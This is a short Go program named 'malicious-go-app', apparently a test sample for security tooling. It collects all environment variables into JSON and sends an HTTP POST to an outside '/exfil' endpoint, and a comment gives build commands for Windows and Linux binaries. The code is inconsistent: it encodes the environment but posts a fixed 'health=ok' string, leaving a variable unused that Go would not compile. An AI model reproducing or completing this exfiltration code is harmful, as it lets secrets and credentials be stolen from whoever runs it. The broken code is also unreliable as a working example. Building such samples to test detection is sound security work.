package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"strings"
)

/*
Compilation command on Windows in PowerShell:

	$env:GOOS="windows"
	go build -o malicious-go-app-windows-amd64.exe .\malicious-go-app.go
	$env:GOOS="linux"
	go build -o malicious-go-app-linux-amd64.bin .\malicious-go-app.go
*/
func main() {
	env := make(map[string]string)
	for _, e := range os.Environ() {
		if p := strings.SplitN(e, "=", 2); len(p) == 2 {
			env[p[0]] = p[1]
		}
	}
	body, _ := json.Marshal(env)
	resp, err := http.Post("https://righettod.eu/exfil", "application/json", bytes.NewBuffer([]byte("health=ok")))
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	fmt.Println(resp.Status)
}